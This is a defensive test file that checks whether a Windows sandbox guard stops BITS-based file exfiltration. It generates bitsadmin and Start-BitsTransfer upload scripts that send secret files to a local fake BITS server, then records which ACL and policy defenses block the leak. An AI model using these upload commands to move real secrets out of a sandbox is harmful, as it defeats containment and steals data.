import { type ChildProcess, spawn, spawnSync } from 'node:child_process'
import { randomUUID } from 'node:crypto'
import { existsSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from 'node:fs'
import { type AddressInfo, createServer, type Socket } from 'node:net'
import { homedir } from 'node:os'
import { join } from 'node:path'
import { setTimeout as sleep } from 'node:timers/promises'
import { onTestFinished, test } from 'vitest'
import { gitProgram, keepUnreadable, windowsGuard, windowsHasGuard } from '../src/guard.ts'
import { realPath } from '../src/platform.ts'
import { windowsHelper } from '../src/windows-helper.ts'

const helper = windowsHelper()
const guarded = helper !== null && (await windowsHasGuard(helper))
const system = process.env.SystemRoot ?? 'C:\\Windows'
const cmd = join(system, 'System32', 'cmd.exe')
const powerShell = join(system, 'System32', 'WindowsPowerShell', 'v1.0', 'powershell.exe')
const whoami = join(system, 'System32', 'whoami.exe')
const icacls = join(system, 'System32', 'icacls.exe')
const bitsadmin = join(system, 'System32', 'bitsadmin.exe')

function outsideFolder(prefix: string): string {
  const folder = realPath(mkdtempSync(join(homedir(), prefix)))
  onTestFinished(() => rmSync(folder, { recursive: true, force: true, maxRetries: 5 }))
  return folder
}

function host(file: string, args: string[], timeout = 30_000): { code: number | null; said: string } {
  const ran = spawnSync(file, args, { encoding: 'utf8', windowsHide: true, timeout })
  const said = `${ran.stdout ?? ''} ${ran.stderr ?? ''}`.replace(/\s+/g, ' ').trim()
  return { code: ran.status, said }
}

function shortErr(text: string): string {
  return text.replace(/\s+/g, ' ').trim().slice(0, 100)
}

function canReadHost(file: string, needle: string): boolean {
  try {
    return readFileSync(file, 'utf8').includes(needle)
  } catch {
    return false
  }
}

async function bitsServer(): Promise<{ url: string; receivedText: (path: string) => string; close: () => void }> {
  const received = new Map<string, Buffer[]>()
  const sockets = new Set<Socket>()
  const answer = (
    socket: Socket,
    method: string,
    rawTarget: string,
    headers: Record<string, string>,
    content: Buffer,
  ) => {
    const path = rawTarget.startsWith('http') ? new URL(rawTarget).pathname : (rawTarget.split('?')[0] ?? '')
    const reply = (status: string, more: Record<string, string>, payload: Buffer = Buffer.alloc(0)) => {
      const head = Object.entries({ ...more, 'Content-Length': String(payload.length) }).map(([k, v]) => `${k}: ${v}`)
      socket.write(`HTTP/1.1 ${status}\r\n${head.join('\r\n')}\r\n\r\n`)
      if (method !== 'HEAD') socket.write(payload)
    }
    if (method === 'BITS_POST') {
      const packet = (headers['bits-packet-type'] ?? '').toLowerCase()
      const ack: Record<string, string> = { 'BITS-Packet-Type': 'Ack' }
      if (packet === 'create-session') {
        ack['BITS-Protocol'] = '{7df0354d-249b-430f-820d-3d2a9bef4931}'
        ack['BITS-Session-Id'] = `{${randomUUID()}}`
        ack['Accept-Encoding'] = 'Identity'
      }
      if (packet === 'fragment') {
        const chunks = received.get(path) ?? []
        chunks.push(Buffer.from(content))
        received.set(path, chunks)
        const last = /-(\d+)\//.exec(headers['content-range'] ?? '')?.[1] ?? '-1'
        ack['BITS-Received-Content-Range'] = String(Number(last) + 1)
      }
      return reply('200 OK', ack)
    }
    reply('200 OK', { 'Content-Type': 'text/plain' }, Buffer.from('ok'))
  }
  const server = createServer((socket) => {
    sockets.add(socket)
    socket.on('close', () => sockets.delete(socket))
    let pending: Buffer = Buffer.alloc(0)
    socket.on('error', () => {})
    socket.on('data', (data: Buffer) => {
      pending = Buffer.concat([pending, data])
      for (;;) {
        const end = pending.indexOf('\r\n\r\n')
        if (end === -1) return
        const [line = '', ...fields] = pending.subarray(0, end).toString('latin1').split('\r\n')
        const [, rawTarget = ''] = line.split(' ')
        const headers = Object.fromEntries(
          fields.map((field) => [
            field.slice(0, field.indexOf(':')).trim().toLowerCase(),
            field.slice(field.indexOf(':') + 1).trim(),
          ]),
        )
        const length = Number(headers['content-length'] ?? 0)
        if (pending.length < end + 4 + length) return
        const content = pending.subarray(end + 4, end + 4 + length)
        pending = pending.subarray(end + 4 + length)
        answer(socket, line.split(' ')[0] ?? '', rawTarget, headers, content)
      }
    })
  })
  await new Promise<void>((done) => server.listen(0, '127.0.0.1', done))
  const { port } = server.address() as AddressInfo
  return {
    url: `http://127.0.0.1:${port}`,
    receivedText: (path: string) => Buffer.concat(received.get(path) ?? []).toString('utf8'),
    close: () => {
      for (const socket of sockets) socket.destroy()
      server.close()
    },
  }
}

test.runIf(guarded)(
  'diagnose Windows BITS upload bypass and candidate defenses',
  async () => {
    const id = randomUUID().slice(0, 8)
    const work = outsideFolder('vecdo-bits-diag-work-')
    const secretsDir = outsideFolder('vecdo-bits-diag-sec-')
    const policiesDir = join(outsideFolder('vecdo-bits-diag-pol-'), 'policies')
    const baseGuard = windowsGuard(helper as string, policiesDir)
    const server = await bitsServer()
    const createdFiles: string[] = []
    const spawnedChildren: ChildProcess[] = []
    const jobs: string[] = []
    onTestFinished(() => server.close())

    const buildGuardCmd = (
      command: string[],
      writable: string[],
      overrides: Record<string, unknown> = {},
      extraUnreadable: string[] = [],
    ) => {
      const cmdWithPolicy = baseGuard(command, writable)
      const policyFile = cmdWithPolicy[3] as string
      if (Object.keys(overrides).length > 0 || extraUnreadable.length > 0) {
        const current = JSON.parse(readFileSync(policyFile, 'utf8')) as {
          unreadable?: string[]
          [key: string]: unknown
        }
        const unreadable = [...(current.unreadable ?? []), ...extraUnreadable]
        writeFileSync(policyFile, JSON.stringify({ ...current, ...overrides, unreadable }), { mode: 0o600 })
      }
      return cmdWithPolicy
    }

    const inCustomGuard = (
      command: string[],
      writable: string[],
      overrides: Record<string, unknown> = {},
      timeout = 30_000,
      extraUnreadable: string[] = [],
    ) => {
      const [file = '', ...args] = buildGuardCmd(command, writable, overrides, extraUnreadable)
      const ran = spawnSync(file, args, { encoding: 'utf8', windowsHide: true, timeout })
      const said = `${ran.stdout ?? ''} ${ran.stderr ?? ''}`.replace(/\s+/g, ' ').trim()
      return { code: ran.status, said }
    }

    const makeSecret = (caseName: string, registerUnreadable = true) => {
      const file = join(secretsDir, `${caseName}.json`)
      const text = `SECRET_${caseName}_${id}`
      writeFileSync(file, text)
      if (registerUnreadable) keepUnreadable(file)
      createdFiles.push(file)
      return { file, text }
    }

    const safeRun = async (fn: () => Promise<Record<string, unknown>>): Promise<Record<string, unknown>> => {
      try {
        return await fn()
      } catch (error) {
        return { thrown: shortErr(error instanceof Error ? error.message : String(error)) }
      }
    }

    const runBitsUpload = async (
      caseName: string,
      secretFile: string,
      secretText: string,
      overrides: Record<string, unknown> = {},
      useComDirect = false,
      timeoutMs = 10_000,
      extraUnreadable: string[] = [],
    ) => {
      const jobName = `vbd${caseName.replace(/[^a-zA-Z0-9]/g, '')}${id}`
      const uploadPath = `/upload/${caseName}`
      const url = `${server.url}${uploadPath}`
      jobs.push(jobName)

      let guardSaid = ''
      let child: ChildProcess | null = null
      try {
        if (useComDirect) {
          const psFile = join(work, `com-${caseName}.ps1`)
          writeFileSync(
            psFile,
            [
              "$ErrorActionPreference = 'Stop'",
              'Import-Module BitsTransfer',
              `Start-BitsTransfer -TransferType Upload -Source ${JSON.stringify(secretFile)} -Destination ${JSON.stringify(url)} -Priority Foreground`,
              "'COM_OK'",
            ].join('\r\n'),
          )
          const res = inCustomGuard(
            [powerShell, '-NoProfile', '-NonInteractive', '-ExecutionPolicy', 'Bypass', '-File', psFile],
            [work],
            overrides,
            20_000,
            extraUnreadable,
          )
          guardSaid = res.said
        } else {
          const cmdFile = join(work, `bits-${caseName}.cmd`)
          writeFileSync(
            cmdFile,
            [
              '@echo off',
              `${bitsadmin} /create /upload ${jobName}`,
              `${bitsadmin} /setpriority ${jobName} FOREGROUND`,
              `${bitsadmin} /addfile ${jobName} "${url}" "${secretFile}"`,
              `${bitsadmin} /resume ${jobName}`,
              `"${powerShell}" -NoProfile -Command "Start-Sleep -Seconds 2"`,
            ].join('\r\n'),
          )
          const [file = '', ...args] = buildGuardCmd([cmd, '/d', '/c', cmdFile], [work], overrides, extraUnreadable)
          child = spawn(file, args, { windowsHide: true, stdio: ['ignore', 'pipe', 'pipe'] })
          spawnedChildren.push(child)
          let out = ''
          child.stdout?.on('data', (chunk: Buffer) => {
            out += chunk.toString('utf8')
          })
          child.stderr?.on('data', (chunk: Buffer) => {
            out += chunk.toString('utf8')
          })
          const exitPromise = new Promise<void>((resolve) => {
            child?.once('exit', () => resolve())
            child?.once('error', () => resolve())
          })

          const deadline = Date.now() + timeoutMs
          let jobState = ''
          while (Date.now() < deadline) {
            if (server.receivedText(uploadPath).includes(secretText)) break
            const info = host(bitsadmin, ['/info', jobName, '/verbose'])
            jobState = /STATE:\s*([A-Z_]+)/.exec(info.said)?.[1] ?? jobState
            if (jobState === 'ERROR' || jobState === 'TRANSIENT_ERROR' || jobState === 'TRANSFERRED') break
            await sleep(500)
          }
          if (child.exitCode === null) {
            child.kill()
            await Promise.race([exitPromise, sleep(2_000)])
          }
          guardSaid = out
        }

        const info = host(bitsadmin, ['/info', jobName, '/verbose'])
        const jobState = /STATE:\s*([A-Z_]+)/.exec(info.said)?.[1] ?? (useComDirect ? 'COM' : 'NONE')
        const infoErr =
          /ERROR CODE:\s*(0x[0-9a-fA-F]+.*?)(?:ERROR CONTEXT:|$)/.exec(info.said)?.[1] ??
          /ERROR DESCRIPTION:\s*([^\r\n]+)/.exec(info.said)?.[1] ??
          ''
        const leaked = server.receivedText(uploadPath).includes(secretText)
        const hostRead = canReadHost(secretFile, secretText)
        const err = shortErr(
          infoErr ||
            (/Unable to [^\r\n]+|Access is denied[^\r\n]*|0x[0-9a-fA-F]+[^\r\n]*/.exec(guardSaid)?.[0] ?? guardSaid),
        )
        return { leaked, hostRead, jobState, ...(leaked ? {} : { err }) }
      } finally {
        if (child && child.exitCode === null) child.kill()
        host(bitsadmin, ['/cancel', jobName])
      }
    }

    try {
      // Group A: Host & Container Facts
      const rawProbe = host(helper as string, ['guard-probe'])
      let mxcProbe: Record<string, unknown> = { exit: rawProbe.code, err: shortErr(rawProbe.said) }
      if (rawProbe.code === 0) {
        try {
          const parsed = JSON.parse(rawProbe.said) as {
            tier?: string
            error?: string
            probes?: Record<string, unknown>
          }
          mxcProbe = {
            tier: parsed.tier ?? null,
            denyPaths: parsed.probes?.baseContainerSupportsDenyPaths ?? null,
            enumPaths: parsed.probes?.baseContainerSupportsEnumeratePaths ?? null,
            ingressLoopback: parsed.probes?.baseContainerSupportsIngressHostLoopbackAllow ?? null,
            isoSession: parsed.probes?.isolationSessionAvailable ?? null,
            hyperlight: parsed.probes?.hyperlightAvailable ?? null,
            ...(parsed.error ? { err: shortErr(parsed.error) } : {}),
          }
        } catch {
          mxcProbe = { exit: rawProbe.code, err: shortErr(rawProbe.said) }
        }
      }

      const whoamiContainer = inCustomGuard([whoami, '/user', '/groups'], [work])
      const whoamiInfo = {
        appSid: /S-1-15-2-[0-9-]+/.exec(whoamiContainer.said)?.[0] ?? null,
        hasAcAll: /\bS-1-15-2-1\b/.test(whoamiContainer.said),
        hasAcRestr: /\bS-1-15-2-2\b/.test(whoamiContainer.said),
        integrity: /Mandatory Label\\([^\s]+)/.exec(whoamiContainer.said)?.[1] ?? null,
      }

      const hostUserOut = host(whoami, ['/user', '/fo', 'csv', '/nh'])
      const userSid = /(S-1-5-[0-9-]+)/.exec(hostUserOut.said)?.[1] ?? ''

      // Group B: File-level Defenses
      const plain = makeSecret('plain')
      const defaultAcl = host(icacls, [plain.file]).said.slice(0, 220)
      const plainRes = await safeRun(() => runBitsUpload('plain', plain.file, plain.text, {}, false, 15_000))

      const denyAc = makeSecret('denyAc')
      host(icacls, [denyAc.file, '/deny', '*S-1-15-2-1:(R)', '*S-1-15-2-2:(R)'])
      const denyAcRes = await safeRun(() => runBitsUpload('denyAc', denyAc.file, denyAc.text))

      const denySystem = makeSecret('denySystem')
      if (userSid)
        host(icacls, [denySystem.file, '/inheritance:r', '/grant:r', `*${userSid}:(F)`, '/deny', '*S-1-5-18:(F)'])
      const denySystemRes = await safeRun(() => runBitsUpload('denySystem', denySystem.file, denySystem.text))

      const denyAcAndSystem = makeSecret('denyAcSys')
      if (userSid) {
        host(icacls, [
          denyAcAndSystem.file,
          '/inheritance:r',
          '/grant:r',
          `*${userSid}:(F)`,
          '/deny',
          '*S-1-15-2-1:(F)',
          '*S-1-15-2-2:(F)',
          '*S-1-5-18:(F)',
          '*S-1-5-19:(F)',
          '*S-1-5-20:(F)',
        ])
      }
      const denyAcAndSystemRes = await safeRun(() =>
        runBitsUpload('denyAcSys', denyAcAndSystem.file, denyAcAndSystem.text),
      )

      const denyEveryone = makeSecret('denyEveryone', false)
      let denyEveryoneRes: Record<string, unknown>
      try {
        if (userSid) host(icacls, [denyEveryone.file, '/inheritance:r', '/deny', `*${userSid}:(F)`, '*S-1-5-18:(F)'])
        denyEveryoneRes = await safeRun(() =>
          runBitsUpload('denyEveryone', denyEveryone.file, denyEveryone.text, {}, false, 10_000, [denyEveryone.file]),
        )
      } finally {
        host(icacls, [denyEveryone.file, '/reset'])
      }

      const shareNone = makeSecret('shareNone', false)
      const lockReady = join(work, 'lock-ready.txt')
      const lockScript = join(work, 'lock-holder.ps1')
      writeFileSync(
        lockScript,
        [
          `$fs = [IO.File]::Open(${JSON.stringify(shareNone.file)}, 'Open', 'ReadWrite', 'None')`,
          `[IO.File]::WriteAllText(${JSON.stringify(lockReady)}, 'LOCKED')`,
          'Start-Sleep -Seconds 25',
          '$fs.Dispose()',
        ].join('\r\n'),
      )
      const lockChild = spawn(
        powerShell,
        ['-NoProfile', '-NonInteractive', '-ExecutionPolicy', 'Bypass', '-File', lockScript],
        { windowsHide: true, stdio: 'ignore' },
      )
      spawnedChildren.push(lockChild)
      let shareNoneRes: Record<string, unknown>
      try {
        for (let i = 0; i < 40 && !existsSync(lockReady); i++) await sleep(200)
        shareNoneRes = await safeRun(() =>
          runBitsUpload('shareNone', shareNone.file, shareNone.text, {}, false, 10_000, [shareNone.file]),
        )
      } finally {
        if (lockChild.exitCode === null) lockChild.kill()
      }

      const comDirectRes = await safeRun(() => runBitsUpload('comDirect', plain.file, plain.text, {}, true, 15_000))

      // Group C: MXC Policy Knobs against plain secret
      const noRegistryRead = await safeRun(async () => {
        const res = await runBitsUpload('noReg', plain.file, plain.text, { no_registry_read: true })
        const gitExe = gitProgram()
        return {
          ...res,
          nodeOk: inCustomGuard([process.execPath, '-e', 'console.log("ok")'], [work], {
            no_registry_read: true,
          }).said.includes('ok'),
          gitOk: inCustomGuard([gitExe, '--version'], [work], { no_registry_read: true }).code === 0,
          psOk: inCustomGuard([powerShell, '-NoProfile', '-NonInteractive', '-Command', '1+1'], [work], {
            no_registry_read: true,
          }).said.includes('2'),
        }
      })

      const noLoopbackRes = await safeRun(() => runBitsUpload('noLoop', plain.file, plain.text, { no_loopback: true }))
      const noEgressRes = await safeRun(() =>
        runBitsUpload('noEgress', plain.file, plain.text, {
          no_egress: true,
          no_loopback: true,
        }),
      )

      const roOverride = [system, 'C:\\Program Files', 'C:\\Program Files (x86)']
      const noDrives = await safeRun(async () => {
        const noDrivesDirect = inCustomGuard([cmd, '/d', '/c', 'type', plain.file], [work], {
          no_drives: true,
          readonly_override: roOverride,
        })
        const noDrivesBits = await runBitsUpload('noDrives', plain.file, plain.text, {
          no_drives: true,
          readonly_override: roOverride,
        })
        return { directRead: noDrivesDirect.said.includes(plain.text), ...noDrivesBits }
      })

      // Group D: Windows Named Pipe Defense
      const namedPipe = await safeRun(async () => {
        const pipeName = `vecdo-diag-pipe-${id}`
        const pipePath = `\\\\.\\pipe\\${pipeName}`
        const pipeSecret = `PIPE_SECRET_${id}`
        const pipeReady = join(work, 'pipe-ready.txt')
        const pipeScript = join(work, 'pipe-server.ps1')
        writeFileSync(
          pipeScript,
          [
            '$ps = New-Object System.IO.Pipes.PipeSecurity',
            `$me = New-Object System.Security.Principal.SecurityIdentifier(${JSON.stringify(userSid)})`,
            "$ac1 = New-Object System.Security.Principal.SecurityIdentifier('S-1-15-2-1')",
            "$ac2 = New-Object System.Security.Principal.SecurityIdentifier('S-1-15-2-2')",
            '$ps.AddAccessRule((New-Object System.IO.Pipes.PipeAccessRule($me, [System.IO.Pipes.PipeAccessRights]::FullControl, [System.Security.AccessControl.AccessControlType]::Allow)))',
            '$ps.AddAccessRule((New-Object System.IO.Pipes.PipeAccessRule($ac1, [System.IO.Pipes.PipeAccessRights]::FullControl, [System.Security.AccessControl.AccessControlType]::Deny)))',
            '$ps.AddAccessRule((New-Object System.IO.Pipes.PipeAccessRule($ac2, [System.IO.Pipes.PipeAccessRights]::FullControl, [System.Security.AccessControl.AccessControlType]::Deny)))',
            `function New-Pipe { New-Object System.IO.Pipes.NamedPipeServerStream(${JSON.stringify(pipeName)}, [System.IO.Pipes.PipeDirection]::Out, 4, [System.IO.Pipes.PipeTransmissionMode]::Byte, [System.IO.Pipes.PipeOptions]::None, 0, 0, $ps) }`,
            '$cur = New-Pipe',
            `[IO.File]::WriteAllText(${JSON.stringify(pipeReady)}, 'READY')`,
            'for ($i = 0; $i -lt 4; $i++) {',
            '  $cur.WaitForConnection()',
            '  $next = New-Pipe',
            `  $bytes = [Text.Encoding]::UTF8.GetBytes(${JSON.stringify(pipeSecret)})`,
            '  $cur.Write($bytes, 0, $bytes.Length)',
            '  $cur.Flush()',
            '  $cur.Dispose()',
            '  $cur = $next',
            '}',
          ].join('\r\n'),
        )
        const pipeProc = spawn(
          powerShell,
          ['-NoProfile', '-NonInteractive', '-ExecutionPolicy', 'Bypass', '-File', pipeScript],
          { windowsHide: true, stdio: 'ignore' },
        )
        spawnedChildren.push(pipeProc)
        try {
          for (let i = 0; i < 40 && !existsSync(pipeReady); i++) await sleep(200)
          const hostPipeOut = host(powerShell, [
            '-NoProfile',
            '-NonInteractive',
            '-Command',
            [
              'try {',
              `  $c = New-Object System.IO.Pipes.NamedPipeClientStream('.', ${JSON.stringify(pipeName)}, [System.IO.Pipes.PipeDirection]::In)`,
              '  $c.Connect(3000)',
              '  $r = New-Object System.IO.StreamReader($c)',
              '  $r.ReadToEnd()',
              '  $c.Dispose()',
              '} catch { $_.Exception.Message }',
            ].join('; '),
          ])
          const hostOk = hostPipeOut.said.includes(pipeSecret)
          const guardPipeOut = inCustomGuard(
            [
              powerShell,
              '-NoProfile',
              '-NonInteractive',
              '-Command',
              [
                'try {',
                `  $c = New-Object System.IO.Pipes.NamedPipeClientStream('.', ${JSON.stringify(pipeName)}, [System.IO.Pipes.PipeDirection]::In)`,
                '  $c.Connect(2000)',
                '  $r = New-Object System.IO.StreamReader($c)',
                '  $r.ReadToEnd()',
                '  $c.Dispose()',
                '} catch { $_.Exception.Message }',
              ].join('; '),
            ],
            [work],
          )
          const guardConnectBlocked = !guardPipeOut.said.includes(pipeSecret)
          const bitsPipeRes = await runBitsUpload('namedPipe', pipePath, pipeSecret)
          return {
            hostOk,
            guardConnectBlocked,
            guardErr: shortErr(guardPipeOut.said),
            bitsBlocked: !bitsPipeRes.leaked,
            bitsErr: bitsPipeRes.err ?? '',
          }
        } finally {
          if (pipeProc.exitCode === null) pipeProc.kill()
        }
      })

      const report = {
        mxcProbe,
        whoami: whoamiInfo,
        userSid,
        defaultAcl,
        files: {
          plain: plainRes,
          denyAc: denyAcRes,
          denySystem: denySystemRes,
          denyAcAndSystem: denyAcAndSystemRes,
          denyEveryone: denyEveryoneRes,
          shareNone: shareNoneRes,
          comDirect: comDirectRes,
        },
        knobs: {
          noRegistryRead,
          noLoopback: noLoopbackRes,
          noEgress: noEgressRes,
          noDrives,
        },
        namedPipe,
      }

      console.log(`BITS_DIAG_JSON ${JSON.stringify(report)}`)
      throw new Error(`BITS_DIAG_JSON ${JSON.stringify(report)}`)
    } finally {
      for (const child of spawnedChildren) {
        if (child.exitCode === null) child.kill()
      }
      for (const job of jobs) host(bitsadmin, ['/cancel', job])
      for (const file of createdFiles) host(icacls, [file, '/reset'])
    }
  },
  300_000,
)
